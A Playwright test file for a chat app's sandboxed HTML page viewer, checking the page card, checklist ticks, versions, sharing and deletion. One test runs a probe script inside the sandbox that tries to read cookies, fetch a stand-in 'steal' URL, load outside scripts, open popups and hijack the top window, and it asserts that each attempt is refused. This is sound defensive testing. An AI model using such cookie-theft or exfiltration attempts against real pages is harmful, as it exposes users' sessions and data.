import { HOME, connectTestDb, deleteBot, expect, expectRefusal, homeApi, makeBot, openShell, seedMessage, shell, test, type MadeBot, type Page, keepShot } from "./harness";
import { bar } from "./appBar";

// Rich HTML pages (D-74), on the Test Preview target, under the API guard. Each test makes its own bot,
// puts a page in its own folder's Pages (uploaded as it is, /files/bot: everyone in the home can open it, D-112 R6)
// and a card of it in the person's direct chat with the bot (written to the database), then uses it as a person
// would: the card, the viewer in place of the chat, ticks, Share, Versions and Restore, links and the doorway to
// apps. The sealed frame is probed from inside, as the page's own script would: it can't read cookies, call
// Mercbot, load anything from outside, submit forms, open popups or frames, or move the window around it, and it
// opens a link or an app only from the person's own click in it. Run with:
// vibe64-helper playwright --target test-app npm-run test:e2e -- tests/e2e/pages.spec.ts
const PAGE = "/files/bot/Pages/probe.html";
const PROBE = `<!DOCTYPE html><html><head><title>Probe page</title></head><body>
<h1>Probe page</h1><p>Everything a page shouldn't be able to do.</p>
<ul class="checklist"><li>First thing</li><li>Second thing</li></ul>
<a class="card" href="https://example.invalid/visit">Example place</a>
<p><a class="app" data-app="contacts" data-screen="stages" data-id="1">Open Contacts</a>
<a class="app" data-app="no-such-app">Open nothing</a>
<a id="away" href="https://example.invalid/away">Away</a></p>
<form id="form" action="/api/session" method="post"><input name="x" value="1"><button id="send">Send</button></form>
<script>window.pageScriptRan = true;
// As it loads, while the click that opened it is still active, the page takes the focus and asks for a link and an app,
// by its own messages and through the helper's doorway.
const ask = () => {
  document.getElementById("away").focus();
  window.focus();
  parent.postMessage({ mercbotPage: 1, kind: "link", href: "https://example.invalid/on-load" }, "*");
  parent.postMessage({ mercbotPage: 1, kind: "open-app", app: "contacts", screen: "list", params: {} }, "*");
  window.mercbot.openApp("contacts", "list");
};
ask();
window.addEventListener("load", ask);</script>
</body></html>`;
test.use({ apiGuard: true });

/** The bots this file's tests made, deleted after each (their chats, pages and versions with them). */
const made: string[] = [];
test.afterEach(async ({ page }) => {
  for (const id of made.splice(0)) await deleteBot(page, id);
});

/**
 * A new bot of the home, with the probe page in its folder's Pages and its card (and a link to it) in the person's
 * direct chat with it, past the chat's first greeting; `versions` are the page's saves, oldest first.
 */
async function botWithPage(page: Page, versions: string[] = []): Promise<MadeBot> {
  const api = await homeApi(page);
  const bot = await makeBot(page, `Paige ${Date.now().toString(36)}`);
  made.push(bot.id);
  const { chat } = bot;
  // Into the bot's own folder (?bot= alone: its folder and the home's), as the file browser's upload puts it there.
  const upload = await page.request.post(`/api${HOME}/files/upload?folder=${encodeURIComponent("/files/bot/Pages")}&bot=${bot.id}`, {
    headers: api.headers,
    multipart: { file: { name: "probe.html", mimeType: "text/html", buffer: Buffer.from(PROBE) } }
  });
  expect(upload.ok(), await upload.text()).toBe(true);
  expect((await upload.json()).path).toBe(PAGE);
  const knex = connectTestDb();
  try {
    const row = await knex("conversations").where({ id: chat.id }).first();
    const at = { homeId: row.workspace_id, chatId: chat.id };
    await seedMessage(knex, { ...at, userId: row.direct_user_id, body: { text: "Make me a probe page" } });
    await seedMessage(knex, { ...at, botId: bot.id, body: { text: `Here it is: [Probe page](${PAGE}).` } });
    await seedMessage(knex, { ...at, botId: bot.id, kind: "page", body: { path: PAGE, title: "Probe page", summary: "Everything a page shouldn't be able to do." } });
    for (const [index, content] of versions.entries()) {
      await knex("page_versions").insert({ workspace_id: row.workspace_id, bot_id: bot.id, path: PAGE, page_key: "e2e-key", kind: index ? "edit" : "save", content });
    }
  } finally {
    await knex.destroy();
  }
  return bot;
}

/** The bot's direct chat with the probe page open over it, as its card opens it. */
const pageOpen = (bot: MadeBot) => `?chat=${bot.chatId}&page=${encodeURIComponent(PAGE)}&pageBot=${bot.id}&pageChat=${bot.chatId}`;

/** The open page, in place of the chat: its region, named "Page: <its title>". */
const view = (page: Page) => page.getByRole("region", { name: /^Page: /u });
/** The open page's sealed frame, named "Page". */
const sealed = (page: Page) => view(page).getByTitle("Page", { exact: true }).contentFrame();
async function sealedFrame(page: Page) {
  await expect(sealed(page).getByRole("heading", { name: "Probe page" })).toBeVisible();
  const frame = page.frames().find((each) => /\/api\/pages\/[^/]+\/probe\.html$/u.test(each.url()));
  expect(frame, "the page's frame, from its page-only address").toBeTruthy();
  return frame!;
}

test("a page's card opens the page in place of the chat; ticks are saved in it; Close goes back", async ({ page, context }, info) => {
  const bot = await botWithPage(page);
  await openShell(page, `?chat=${bot.chatId}`);
  // The card in the chat: a group named by its page (MercbotPageCard.vue).
  const card = shell.chat(page).getByRole("group", { name: "Page: Probe page" });
  await expect(card).toBeVisible();
  await expect(card.frameLocator("iframe").getByRole("heading", { name: "Probe page" })).toBeVisible();
  await keepShot(page, info.outputPath("card.png"));

  await card.getByRole("button", { name: "Open page Probe page" }).click();
  await expect.poll(() => new URL(page.url()).searchParams.get("page"), "the open page is in the address").toBe(PAGE);
  expect(new URL(page.url()).searchParams.get("pageBot"), "with the bot whose folder holds it").toBe(bot.id);
  await expect(view(page).getByText("Probe page", { exact: true })).toBeVisible();
  await expect(shell.chat(page).getByRole("textbox", { name: `Message ${bot.name}` }), "the composer stays, sending to the bot").toBeVisible();
  await sealedFrame(page);
  await expect(sealed(page).getByText("0 of 2 done")).toBeVisible();
  // The page takes the focus and asks for a link and an app as it loads: the click that opened it doesn't count as one in it.
  await expect.poll(() => page.evaluate(() => document.activeElement?.getAttribute("title")), "the page took the focus").toBe("Page");
  // jskit-test: fixed-wait - the window in which no tab and no app may open
  await page.waitForTimeout(500);
  expect(context.pages(), "no tab opened").toHaveLength(1);
  expect(new URL(page.url()).pathname, "no app opened").toBe(HOME);

  const ticked = page.waitForResponse((response) => new URL(response.url()).pathname.endsWith(`/bots/${bot.id}/pages/ticks`));
  await sealed(page).getByRole("switch", { name: "Second thing" }).check();
  expect((await ticked).ok()).toBe(true);
  await expect(sealed(page).getByText("1 of 2 done")).toBeVisible();
  const file = await (await page.request.get(`/api${HOME}/files/content?path=${encodeURIComponent(PAGE)}&bot=${bot.id}`)).text();
  expect(file).toMatch(/<li>First thing<\/li><li data-done="">Second thing<\/li>/u);
  await keepShot(page, info.outputPath("viewer.png"));

  // Reloaded, the page is still open and still ticked.
  await page.reload();
  await expect(sealed(page).getByText("1 of 2 done")).toBeVisible();
  await view(page).getByRole("button", { name: "Close page" }).click();
  await expect(view(page)).toHaveCount(0);
  await expect(page).not.toHaveURL(/[?&]page=/u);
  await expect(shell.chat(page).getByText("Make me a probe page")).toBeVisible();

  // The reply's inline link opens it too.
  await shell.chat(page).getByRole("link", { name: "Probe page", exact: true }).click();
  await expect(view(page)).toBeVisible();
});

test("a sealed page can't read cookies, call Mercbot, load from outside, submit forms, open popups or frames, or move the window", async ({ page, context }) => {
  // The probe's own calls to Mercbot, which the page's policy and the browser stop on purpose.
  expectRefusal("no answer (csp): GET /api/session", "no answer (net::ERR_BLOCKED_BY_ORB): GET /api/session?probe=cookie");
  const bot = await botWithPage(page);
  await openShell(page, pageOpen(bot));
  const frame = await sealedFrame(page);
  const shellUrl = page.url();
  // Every request the page started, and those that reached a server and were answered: the browser
  // reports a request the policy then blocks too.
  const fromFrame: { url: string; method: string; cookie: boolean }[] = [];
  const answered: string[] = [];
  page.on("request", async (request) => {
    if (request.frame() !== frame) return;
    const headers = await request.allHeaders().catch(() => ({} as Record<string, string>));
    fromFrame.push({ url: request.url(), method: request.method(), cookie: "cookie" in headers });
  });
  page.on("requestfinished", (request) => {
    if (request.frame() === frame) answered.push(request.url());
  });
  const popups: string[] = [];
  context.on("page", (other) => popups.push(other.url()));

  const found = await frame.evaluate(async () => {
    const violated = new Set<string>();
    document.addEventListener("securitypolicyviolation", (event) => violated.add(event.effectiveDirective));
    const attempt = async (work: () => unknown) => {
      try {
        const result = await work();
        return result === undefined ? "done" : String(result);
      } catch (error) {
        return `refused: ${(error as Error).name}`;
      }
    };
    const loads = (element: HTMLImageElement | HTMLScriptElement, src: string) => new Promise((resolve) => {
      element.onload = () => resolve("loaded");
      element.onerror = () => resolve("refused");
      element.src = src;
      document.body.append(element);
    });
    const result = {
      origin: window.origin,
      cookie: await attempt(() => document.cookie),
      storage: await attempt(() => window.localStorage.length),
      fetch: await attempt(() => fetch("/api/session").then((response) => response.status)),
      outsideFetch: await attempt(() => fetch("https://example.invalid/steal?x=1").then((response) => response.status)),
      xhr: await new Promise((resolve) => {
        const request = new XMLHttpRequest();
        request.onload = () => resolve(`loaded ${request.status}`);
        request.onerror = () => resolve("refused");
        try {
          request.open("GET", "/api/session");
          request.send();
        } catch (error) {
          resolve(`refused: ${(error as Error).name}`);
        }
      }),
      beacon: await attempt(() => navigator.sendBeacon("/api/session", "x")),
      socket: await new Promise((resolve) => {
        try {
          const socket = new WebSocket("wss://example.invalid/");
          socket.onopen = () => resolve("open");
          socket.onerror = () => resolve("refused");
        } catch (error) {
          resolve(`refused: ${(error as Error).name}`);
        }
      }),
      outsideImage: await loads(new Image(), "https://example.invalid/pixel.png"),
      outsideScript: await loads(document.createElement("script"), "https://example.invalid/library.js"),
      parentDocument: await attempt(() => window.parent.document.cookie),
      topLocation: await attempt(() => window.top!.location.href),
      popup: await attempt(() => (window.open("https://example.invalid/popup") === null ? "blocked" : "opened")),
      worker: await new Promise((resolve) => {
        try {
          const worker = new Worker("data:text/javascript,postMessage(1)");
          worker.onmessage = () => resolve("ran");
          // Refused as the policy says so (worker-src), or as the worker fails: no time is waited out.
          document.addEventListener("securitypolicyviolation", (event) => {
            if (event.effectiveDirective === "worker-src") resolve("refused");
          });
          worker.onerror = () => resolve("refused");
        } catch (error) {
          resolve(`refused: ${(error as Error).name}`);
        }
      }),
      sameOriginImage: await loads(new Image(), "/api/session?probe=cookie"),
      // Refused as soon as the policy says so; a frame the policy let through is still seen 800 ms on.
      frame: await new Promise((resolve) => {
        document.addEventListener("securitypolicyviolation", (event) => {
          if (event.effectiveDirective === "frame-src") resolve("refused");
        });
        const inner = document.createElement("iframe");
        inner.src = "/api/session?probe=frame";
        document.body.append(inner);
        // jskit-test: fixed-wait - the window in which a frame the policy let through must not be seen loading
        setTimeout(() => resolve("loaded"), 800);
      })
    };
    // Submitting the form and moving the window around the page do nothing the page can see.
    (document.getElementById("form") as HTMLFormElement).requestSubmit();
    try {
      window.top!.location.href = "https://example.invalid/taken";
    } catch {
      // A sandboxed page may also be told so.
    }
    // jskit-test: fixed-wait - the window in which the form and the window's move must change nothing the page can see
    await new Promise((resolve) => setTimeout(resolve, 800));
    return { ...result, violated: [...violated].sort(), stillHere: document.querySelector("h1")?.textContent };
  });

  // Each attempt's outcome in the run's own Chromium, exactly: refused by the sandbox (SecurityError), by the page's
  // policy (a TypeError for a fetch, an error event for the rest), or blocked. A beacon the policy stops still answers
  // true (Chromium reports it queued, as if the network failed after), so what shows it went nowhere is `answered` below;
  // the picture asked of Mercbot is let through by the policy (img-src 'self') and refused as no picture.
  expect(found).toEqual({
    origin: "null",
    cookie: "refused: SecurityError",
    storage: "refused: SecurityError",
    fetch: "refused: TypeError",
    outsideFetch: "refused: TypeError",
    xhr: "refused",
    beacon: "true",
    socket: "refused",
    outsideImage: "refused",
    outsideScript: "refused",
    parentDocument: "refused: SecurityError",
    topLocation: "refused: SecurityError",
    popup: "blocked",
    worker: "refused",
    sameOriginImage: "refused",
    frame: "refused",
    violated: ["connect-src", "frame-src", "img-src", "script-src-elem", "worker-src"],
    stillHere: "Probe page"
  });
  expect(page.url(), "the window around the page didn't move").toBe(shellUrl);
  expect(popups).toEqual([]);
  // Nothing the page asked for carried the person's cookies, and nothing reached a server but the page's
  // own address and the picture it was allowed to load from Mercbot.
  expect(fromFrame.filter((request) => request.cookie)).toEqual([]);
  expect(fromFrame.filter((request) => request.method !== "GET")).toEqual([]);
  expect(answered.filter((url) => !/\/api\/pages\/|\/api\/session\?probe=cookie$/u.test(url))).toEqual([]);
  expect(fromFrame.find((request) => request.url.endsWith("/api/session?probe=cookie")), "the picture asked of Mercbot went without cookies")
    .toMatchObject({ method: "GET", cookie: false });

  // Messages the page sends without the person's click open nothing; one from elsewhere is ignored.
  await frame.evaluate(() => {
    window.parent.postMessage({ mercbotPage: 1, kind: "link", href: "https://example.invalid/sneaky" }, "*");
    window.parent.postMessage({ mercbotPage: 1, kind: "open-app", app: "contacts", screen: "list", params: {} }, "*");
  });
  await page.evaluate(() => window.postMessage({ mercbotPage: 1, kind: "open-app", app: "contacts", screen: "list", params: {} }, "*"));
  // jskit-test: fixed-wait - the window in which no popup and no app may open
  await page.waitForTimeout(800);
  expect(popups).toEqual([]);
  expect(page.url()).toBe(shellUrl);
});

test("a link the person clicks opens outside; the doorway opens only the home's apps, in their own view", async ({ page, context }) => {
  // The doorway asks for the one app it names (D-218): one the home doesn't have is the server's 404.
  expectRefusal(`404 GET /api${HOME}/apps/no-such-app`);
  const bot = await botWithPage(page);
  await openShell(page, pageOpen(bot));
  await sealedFrame(page);
  // The outside site, answered here so the new tab has a page to look from.
  await context.route("https://example.invalid/**", (route) => route.fulfill({ contentType: "text/html", body: "<p>Away</p>" }));
  const opened = context.waitForEvent("page");
  await sealed(page).getByRole("link", { name: "Away" }).click();
  const away = await opened;
  await away.waitForLoadState();
  expect(away.url()).toBe("https://example.invalid/away");
  expect(await away.evaluate(() => window.opener), "the new tab can't reach Mercbot's window").toBeNull();
  await away.close();

  await sealed(page).getByRole("link", { name: "Open nothing" }).click();
  await expect(page.getByText("There's no app \"no-such-app\" in this home.", { exact: true })).toBeVisible();
  await expect(view(page)).toBeVisible();

  // The app opens the one way an app opens (D-202): on its own screen above the bar, at the screen asked for, and its
  // close comes back to the page.
  await sealed(page).getByRole("link", { name: "Open Contacts" }).click();
  const contacts = page.getByTestId("switcher-frame-contacts");
  await expect(contacts, "only the parameters its screen takes").toHaveAttribute("src", new RegExp(`${HOME}/apps/contacts/stages\\?in=panel&on=layer$`, "u"));
  await expect(bar(page).getByTestId("switcher-contacts")).toHaveAttribute("aria-current", "page");
  await page.frameLocator('[data-testid="switcher-frame-contacts"]').getByTestId("jskit-shell-back").click();
  await expect(sealed(page).getByRole("heading", { name: "Probe page" })).toBeVisible();
});

test("Versions lists the page's saves and Restore brings an earlier one back", async ({ page }) => {
  const old = PROBE.replace("Everything a page shouldn't be able to do.", "The first version.");
  const bot = await botWithPage(page, [old, PROBE]);
  await openShell(page, pageOpen(bot));
  await sealedFrame(page);
  await view(page).getByRole("button", { name: "More" }).click();
  await page.getByRole("menu", { name: "More" }).getByRole("menuitem", { name: "Versions", exact: true }).click();
  const versions = page.getByRole("dialog", { name: "Versions of Probe page" });
  // Each save is numbered, newest first, and Restore asks first (the review of 19 Dec).
  await expect(versions.getByText(`Version 2 · Changed by ${bot.name} (showing)`, { exact: true })).toBeVisible();
  await versions.getByRole("button", { name: "Restore" }).click();
  const asking = page.getByRole("dialog", { name: "Restore version 1?" });
  await asking.getByRole("button", { name: "Restore" }).click();
  await expect(versions.getByText("Version 3 · Restored by you (showing)", { exact: true })).toBeVisible();
  await expect(sealed(page).getByText("The first version.", { exact: true })).toBeVisible();
  await expect(page.getByText("Version restored", { exact: true })).toBeVisible();
});

// The Library is on the bot's card (D3), beside its direct chat: what it made in the chats the person can open.
test("the Library's Share… is the page's Share, and Delete ends its versions and marks its card", async ({ page }) => {
  const bot = await botWithPage(page, [PROBE]);
  await openShell(page, `?chat=${bot.chatId}`);
  const chat = shell.chat(page);
  await shell.chatChip(page, bot.name).click();
  const details = shell.botCard(page, bot.name);
  await details.getByRole("tab", { name: "Library" }).click();
  // Its row: the list item holding "Open Probe page", in its day's list.
  const row = details.getByRole("listitem").filter({ has: page.getByRole("button", { name: "Open Probe page" }) });
  const menu = shell.menuItems(page);

  // A page in the bot's own folder is for everyone in the home (R6): its hover card and its Share say so alike.
  await row.hover();
  const readersLine = page.getByRole("tooltip").filter({ hasText: "Probe page" }).getByText(/^\s*Everyone in /u);
  await expect(readersLine, "a web page in the bot's folder is the home's").toBeVisible();
  const readers = String(await readersLine.textContent()).trim();
  await row.getByRole("button", { name: "More for Probe page" }).click();
  await menu.filter({ hasText: "Share…" }).click();
  const share = page.getByRole("dialog", { name: "Share “Probe page”" });
  await expect(share.getByText(readers, { exact: true }), "Share names the same people as the hover card").toBeVisible();
  await expect(share.getByRole("radio"), "no choice of who: where it's kept says it").toHaveCount(0);
  await share.getByRole("button", { name: "Close" }).click();
  await expect(share).toBeHidden();

  await row.getByRole("button", { name: "More for Probe page" }).click();
  await menu.filter({ hasText: "Delete" }).click();
  await shell.question(page).getByRole("button", { name: "Delete" }).click();
  await expect(row).toHaveCount(0);
  await expect(chat.getByRole("button", { name: "Page Probe page, deleted" }), "its card stays, marked deleted").toBeDisabled();

  const knex = connectTestDb();
  try {
    expect(await knex("page_versions").where({ bot_id: bot.id, path: PAGE }).count("* as n").first(), "its versions").toEqual({ n: "0" });
  } finally {
    await knex.destroy();
  }
});
